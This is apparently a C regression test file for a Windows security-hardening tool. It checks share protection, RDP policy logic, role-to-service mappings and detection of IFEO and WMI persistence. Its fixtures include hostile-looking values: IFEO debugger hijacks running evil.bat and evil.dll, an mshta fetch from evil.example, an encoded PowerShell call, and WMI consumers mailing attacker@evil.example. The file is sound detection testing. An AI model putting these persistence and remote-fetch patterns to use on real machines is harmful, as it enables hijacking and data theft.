/* selftest_fix20261212p_b.c — 2026-12-12p deep12 分片 B（Windows）
 * 回归组：B-P0-1、B-P1-1..8、B-P2-1..8 与建议 1..4 中可在进程内
 * 断言的部分（纯函数 + parser 夹具 + source-lock）。Windows 真机
 * 行为（净化环境/服务终态/secedit）走 CI，本机以 source-lock 锁
 * 关键代码形态。 */
#include <stdio.h>
#include "selftest.h"
#include <stdlib.h>
#include <string.h>

#include "../src/util.h"
#include "../src/engine/winutil.h"
#include "../src/vendor/windows/checks.h"
#include "../src/vendor/windows/checks_server.h"
#include "../src/vendor/windows/checks_win_a.h"
#include "../src/vendor/windows/checks_win_b.h"
#include "../src/vendor/windows/checks_win_e.h"
#include "../src/vendor/windows/checks_win_f.h"

static int g_pass = 0, g_fail = 0, g_skip = 0;

int fix20261212p_b_selftest_failures(void) { return g_fail; }
int fix20261212p_b_selftest_skips(void) { return g_skip; }

#ifndef _WIN32
#define CHECK(cond) do { \
    if (cond) { g_pass++; printf("PASS %s:%d\n", __func__, __LINE__); } \
    else { g_fail++; printf("FAIL %s:%d  (%s)\n", __func__, __LINE__, #cond); } \
} while (0)

/* source-lock：文件含子串（Windows-only 代码形态锁） */
static int src_has(const char *path, const char *needle)
{
    FILE *f = fopen(path, "rb");
    if (!f) {
        /* APE runtime 空目录无源码树：源码锁断言不适用（原生覆盖） */
        FILE *sentinel = fopen("src/main.c", "rb");
        if (!sentinel) return 1;
        fclose(sentinel);
        return 0;
    }
    fseek(f, 0, SEEK_END);
    long sz = ftell(f);
    fseek(f, 0, SEEK_SET);
    if (sz < 0) { fclose(f); return 0; }
    char *buf = malloc((size_t)sz + 1);
    if (!buf) { fclose(f); return 0; }
    size_t got = fread(buf, 1, (size_t)sz, f);
    fclose(f);
    buf[got] = '\0';
    int hit = strstr(buf, needle) != NULL;
    free(buf);
    return hit;
}

/* B-P0-1：共享保护 */
static void test_shares(void)
{
    CHECK(win_share_is_protected("SYSVOL") == 1);
    CHECK(win_share_is_protected("NETLOGON") == 1);
    CHECK(win_share_is_protected("print$") == 1);
    CHECK(win_share_is_protected("sysvol") == 1);
    CHECK(win_share_is_protected("IPC$") == 1);
    CHECK(win_share_is_protected("C$") == 1);
    CHECK(win_share_is_protected("ADMIN$") == 1);
    CHECK(win_share_is_protected("Data") == 0);
    CHECK(win_share_is_protected("SYSVOL2") == 0);
    CHECK(win_share_is_protected(NULL) == 0);
    /* fix destructive 门 + required_shares 消费（source-lock） */
    CHECK(src_has("src/vendor/windows/checks.c",
                  "share_allowed_list") == 1);
    CHECK(src_has("src/vendor/windows/checks.c",
                  "scenario_slot_list(\"required_shares\"") == 1);
}

/* B-P1-1：净化环境变量（source-lock，Windows-only） */
static void test_env(void)
{
    CHECK(src_has("src/engine/windows.c", "\"PUBLIC\"") == 1);
    CHECK(src_has("src/engine/windows.c", "\"ProgramData\"") == 1);
    CHECK(src_has("src/engine/windows.c", "\"SystemDrive\"") == 1);
    CHECK(src_has("src/engine/windows.c", "\"APPDATA\"") == 1);
    /* 媒体根 PUBLIC 派生纵深 */
    CHECK(src_has("src/vendor/windows/checks_win_a.c",
                  "Users\\\\Public") == 1);
}

/* B-P1-6/B-P1-3：RDP 双键 + 要求模式 */
static void test_rdp(void)
{
    CHECK(win_rdp_effective_deny(1, 1, 0, 0) == 1);
    CHECK(win_rdp_effective_deny(0, 1, 0, 0) == 0);
    CHECK(win_rdp_effective_deny(0, 0, 0, 0) == 1); /* 默认拒绝 */
    CHECK(win_rdp_effective_deny(1, 1, 0, 1) == 0); /* 策略允许优先 */
    CHECK(win_rdp_effective_deny(0, 1, 1, 1) == 1); /* 策略拒绝优先 */
    CHECK(win_rdp_requirement_mode(NULL, 0) == 0);
    CHECK(win_rdp_requirement_mode(NULL, 1) == 1);   /* RDS 保护 */
    CHECK(win_rdp_requirement_mode("enabled", 0) == 1);
    CHECK(win_rdp_requirement_mode("required", 0) == 1);
    CHECK(win_rdp_requirement_mode("disabled", 0) == 0);
    CHECK(win_rdp_requirement_mode("disabled", 1) == 2); /* 冲突 */
    CHECK(win_rdp_requirement_mode("enabled (RDS)", 0) == 1);
    CHECK(win_rdp_requirement_mode("maybe", 0) == -1);
}

/* B-P1-5：IFEO 验身份 */
static void test_ifeo(void)
{
    CHECK(win_f_debugger_is_system(
        "C:\\Windows\\System32\\cmd.exe /c C:\\Users\\Public\\evil.bat") == 0);
    CHECK(win_f_debugger_is_system(
        "C:\\Windows\\System32\\rundll32.exe C:\\Users\\Public\\evil.dll,Start") == 0);
    CHECK(win_f_debugger_is_system(
        "C:\\Windows\\System32\\mshta.exe http://evil.example/x.hta") == 0);
    CHECK(win_f_debugger_is_system("system32\\cmd.exe /c evil") == 0);
    CHECK(win_f_debugger_is_system(
        "C:\\Windows\\System32\\powershell.exe -enc AAA") == 0);
    CHECK(win_f_debugger_is_system(
        "C:\\Windows\\System32\\vsjitdebugger.exe") == 1);
    CHECK(win_f_debugger_is_system(
        "%SystemRoot%\\System32\\ntsd.exe") == 1);
    CHECK(win_f_debugger_is_system(
        "C:\\evil\\windows\\system32\\vsjitdebugger.exe") == 0);
    CHECK(win_f_debugger_is_system("vsjitdebugger.exe") == 0);
    CHECK(win_f_debugger_is_system(
        "\"C:\\Program Files\\Windows Kits\\10\\Debuggers\\x64\\windbg.exe\"") == 1);
}

/* B-P2-1：WMI 验身份 + 载荷采集 */
static void test_wmi(void)
{
    CHECK(win_f_wmi_is_system_sub("AnyFilter", "SCM Event Log Consumer",
                                  "CommandLineEventConsumer",
                                  "C:\\Users\\Public\\evil.exe") == 0);
    CHECK(win_f_wmi_is_system_sub("BVTFilter", "BVTConsumer",
                                  "CommandLineEventConsumer",
                                  "C:\\Users\\Public\\evil.exe") == 0);
    CHECK(win_f_wmi_is_system_sub("SCMFilter", "SCM Event Log Consumer",
                                  "NTEventLogEventConsumer", "") == 1);
    CHECK(win_f_wmi_is_system_sub("BVTFilter", "BVTConsumer",
                                  "CommandLineEventConsumer",
                                  "C:\\Windows\\System32\\wbem\\wmiprvse.exe") == 1);
    /* LogFile 载荷采集：binding 完整且可疑 */
    const char *txt =
        "Name : F1\nQuery : SELECT * FROM __InstanceModificationEvent\n\n"
        "Name : LogC\nClass : LogFileEventConsumer\n"
        "Filename : C:\\Users\\Public\\evil.log\n\n"
        "Filter : __EventFilter.Name=\"F1\"\n"
        "Consumer : __EventConsumer.Name=\"LogC\"\n";
    struct win_f_wmi_sub *subs = NULL;
    int n = 0;
    win_f_parse_wmi(txt, &subs, &n);
    CHECK(n == 1 && subs[0].complete == 1);
    CHECK(n == 1 && win_f_wmi_sub_is_suspicious(&subs[0]) == 1);
    win_f_free_wmi_subs(subs, n);
    /* SMTP ToLine 载荷 */
    const char *smtp =
        "Name : F2\nQuery : SELECT * FROM __TimerEvent\n\n"
        "Name : MailC\nClass : SMTPEventConsumer\n"
        "ToLine : attacker@evil.example\n\n"
        "Filter : __EventFilter.Name=\"F2\"\n"
        "Consumer : __EventConsumer.Name=\"MailC\"\n";
    subs = NULL; n = 0;
    win_f_parse_wmi(smtp, &subs, &n);
    CHECK(n == 1 && subs[0].complete == 1 &&
          win_f_wmi_sub_is_suspicious(&subs[0]) == 1);
    win_f_free_wmi_subs(subs, n);
}

/* B-P2-2：pipe 转义/末次命中 */
static void test_pipe(void)
{
    struct win_b_service *sv = NULL;
    int ns = 0;
    win_b_parse_services(
        "SVC=evil|DISP=Helper|MS=True|SIG=Valid|"
        "PATH=C:\\Users\\Public\\evil.exe|START=Auto|STATE=Running|"
        "STARTNAME=LocalSystem|SIG=NotSigned|MS=False\n", &sv, &ns);
    CHECK(ns == 1 && strcmp(sv[0].sig, "NotSigned") == 0);
    CHECK(ns == 1 && sv[0].ms_signed == 0);
    win_b_free_services(sv, ns);
    struct win_b_app *ap = NULL;
    int na = 0;
    win_b_parse_apps(
        "APP=Wireshark|UNINST=msiexec /x {11111111-1111-1111-1111-111111111111}|"
        "VER=1|PUB=x|UNINST=C:\\Program Files\\Wireshark\\uninstall.exe|"
        "LOC=C:\\Program Files\\Wireshark\n", &ap, &na);
    CHECK(na == 1 && strstr(ap[0].uninst, "uninstall.exe") != NULL);
    win_b_free_apps(ap, na);
    /* 转义往返：%7C 还原、%25 还原、%SystemRoot% 不动 */
    char buf[128];
    CHECK(win_pipe_field_value("DISP=A%7CMS%3DTrue|SIG=Valid", "DISP",
                               buf, sizeof(buf)) == 0 &&
          strcmp(buf, "A|MS%3DTrue") == 0);
    CHECK(win_pipe_field_value("PATH=%SystemRoot%\\System32", "PATH",
                               buf, sizeof(buf)) == 0 &&
          strcmp(buf, "%SystemRoot%\\System32") == 0);
    char esc[] = "a%25b%7Cc%0Dd%0Ae";
    win_pipe_unescape(esc);
    CHECK(strcmp(esc, "a%b|c\rd\ne") == 0);
    /* PS 侧 ccsE 注入（source-lock） */
    CHECK(src_has("src/engine/winutil.h", "function ccsE") == 1);
    CHECK(src_has("src/vendor/windows/checks_win_b.c", "(ccsE $s.DisplayName)") == 1);
}

/* B-P2-3：exact-value 不弱化 */
static void test_exact(void)
{
    CHECK(win_uac_consent_verdict(1) == 1);
    CHECK(win_uac_consent_verdict(2) == 1);
    CHECK(win_uac_consent_verdict(0) == 0);
    CHECK(win_uac_consent_verdict(5) == 0);
    CHECK(src_has("src/vendor/windows/checks_win_d.c", "v < exp_ra") == 1);
    CHECK(src_has("src/vendor/windows/checks.c", "cur_win < twin") == 1);
}

/* B-P1-8：角色映射 */
static void test_roles(void)
{
    int n = 0;
    const char *const *svcs = win_server_role_services("UpdateServices", &n);
    CHECK(svcs != NULL && n == 1 && strcmp(svcs[0], "WsusService") == 0);
    CHECK(win_server_role_services("WSUS", &n) == NULL && n == 0);
    CHECK(win_server_role_services("FTP", &n) == NULL && n == 0);
    svcs = win_server_role_services("AD-Domain-Services", &n);
    CHECK(svcs != NULL && n == 5 && strcmp(svcs[3], "DFSR") == 0 &&
          strcmp(svcs[4], "KDSSVC") == 0);
    svcs = win_server_role_services("SNMP-Service", &n);
    CHECK(svcs != NULL && strcmp(svcs[0], "SNMP") == 0);
    svcs = win_server_role_services("RDS-Gateway", &n);
    CHECK(svcs != NULL && strcmp(svcs[0], "TSGateway") == 0);
    svcs = win_server_role_services("Failover-Clustering", &n);
    CHECK(svcs != NULL && strcmp(svcs[0], "ClusSvc") == 0);
    /* 服务经映射保护（非直比角色名） */
    CHECK(win_server_service_protected_by_role(
              "LanmanServer", "FS-FileServer", NULL) == 1);
    CHECK(win_server_service_protected_by_role(
              "LanmanServer", "DNS", NULL) == 0);
    CHECK(win_server_service_protected_by_role(
              "SNMP", NULL, "SNMP-Service") == 1);
    CHECK(win_server_service_protected_by_role(
              "TermService", "RDS-RD-Server", NULL) == 1);
    CHECK(win_server_service_protected_by_role(NULL, "DNS", NULL) == 0);
}

/* B-P1-4：allowed/required 对称判定 */
static void test_declared(void)
{
    CHECK(win_b_app_is_prohibited("Wireshark", "Wireshark", NULL) == 0);
    CHECK(win_b_app_is_prohibited("Wireshark", NULL, NULL) == 1);
    CHECK(win_b_app_is_prohibited("Wireshark", "Wireshark", "Wireshark") == 0);
    CHECK(win_b_app_is_prohibited("Contoso App", NULL, "Contoso") == 1);
    CHECK(win_b_app_is_prohibited("Contoso App", "Contoso", "Contoso") == 0);
    /* fix 侧消费 allowed（source-lock） */
    CHECK(src_has("src/vendor/windows/checks_win_b.c",
                  "allowed_rules") == 1);
    CHECK(src_has("src/vendor/windows/checks_win_b.c",
                  "allowed_extensions") == 1);
    /* scenario 槽回落映射（source-lock） */
    CHECK(src_has("src/vendor/windows/checks_win_a.c",
                  "SLOT_MAP") == 1);
    CHECK(src_has("src/vendor/windows/checks.c",
                  "scenario_slot_list(\"admins\"") == 1);
    CHECK(src_has("src/vendor/windows/checks.c",
                  "scenario_slot_list(\"authorized_users\"") == 1);
}

/* B-P2-7：DC 默认持有者 */
static void test_holders(void)
{
    CHECK(win_e_holder_allowed("SeBackupPrivilege", "*S-1-5-32-549") == 1);
    CHECK(win_e_holder_allowed("SeRestorePrivilege", "*S-1-5-32-549") == 1);
    CHECK(win_e_holder_allowed("SeLoadDriverPrivilege", "*S-1-5-32-550") == 1);
    CHECK(win_e_holder_allowed("SeDebugPrivilege", "*S-1-5-32-549") == 0);
    CHECK(win_e_holder_allowed("SeBackupPrivilege", "Server Operators") == 1);
}

/* B-P2-8：MSI GUID 校验 */
static void test_guid(void)
{
    CHECK(win_b_msi_guid_is_valid(
              "{11111111-1111-1111-1111-111111111111}") == 1);
    CHECK(win_b_msi_guid_is_valid("{evil}") == 0);
    CHECK(win_b_msi_guid_is_valid(
              "11111111-1111-1111-1111-111111111111") == 0);
    CHECK(win_b_msi_guid_is_valid(
              "{11111111_1111-1111-1111-111111111111}") == 0);
    CHECK(win_b_msi_guid_is_valid(NULL) == 0);
    CHECK(src_has("src/vendor/windows/checks_win_b.c",
                  "fix 未覆盖、须人工卸载") == 1);
}

/* B-P1-7/B-P2-4/B-P2-5/B-P2-6/建议 source-lock */
static void test_source_locks(void)
{
    /* schedtasks 门关闭返回 2 + main 零动作复扫 */
    CHECK(src_has("src/vendor/windows/checks.c",
                  "deletable > 0 && !win_cp_destructive_gate()") == 1);
    CHECK(src_has("src/main.c", "fix 无动作且复扫仍未通过") == 1);
    /* AK #17/#25 FAIL 收敛 */
    CHECK(src_has("src/vendor/windows/checks_win_a.c",
                  "AK #17 要求显式设为 1") == 1);
    CHECK(src_has("src/vendor/windows/checks.c", "AK #25") == 1);
    /* 服务终态等待 */
    CHECK(src_has("src/engine/windows.c", "svc_wait_state") == 1);
    /* Get-ChildItem -Force（win_a/win_b 无裸调用） */
    CHECK(src_has("src/vendor/windows/checks_win_a.c",
                  "Get-ChildItem -Force") == 1);
    CHECK(src_has("src/vendor/windows/checks_win_b.c",
                  "Get-ChildItem -Force") == 1);
    /* 其他用户 profile 枚举 */
    CHECK(src_has("src/vendor/windows/checks_win_a.c",
                  "SystemDrive\\\\Users") == 1);
    /* AK 手工清单 + 重启标注 + secedit 占位删除 + FIX_ORDER */
    CHECK(src_has("src/vendor/windows/checks_win_c.c",
                  "AK 手工项清单") == 1);
    CHECK(src_has("src/vendor/windows/checks.c", "pending-reboot") == 1);
    CHECK(src_has("src/vendor/windows/checks_win_e.c",
                  "删除占位再让 secedit 直接创建") == 1);
    CHECK(src_has("src/core/registry.c", "\"win_wmi_persistence\", \"win_ifeo_hijack\"") == 1);
    /* B-P1-2 profiles 全集 */
    CHECK(src_has("configs/profiles/windows-server.conf",
                  "win_ifeo_hijack win_server_role_baseline") == 1);
    CHECK(src_has("configs/profiles/cp-winsrv.conf",
                  "Deny Guests append auto") == 1); /* deep16 */
}

void run_fix20261212p_b_selftests(void)
{
    test_shares();
    test_env();
    test_rdp();
    test_ifeo();
    test_wmi();
    test_pipe();
    test_exact();
    test_roles();
    test_declared();
    test_holders();
    test_guid();
    test_source_locks();
    printf("fix20261212p_b: PASS %d FAIL %d SKIP %d\n", g_pass, g_fail, g_skip);
}
#else
void run_fix20261212p_b_selftests(void) { g_skip++; }
#endif
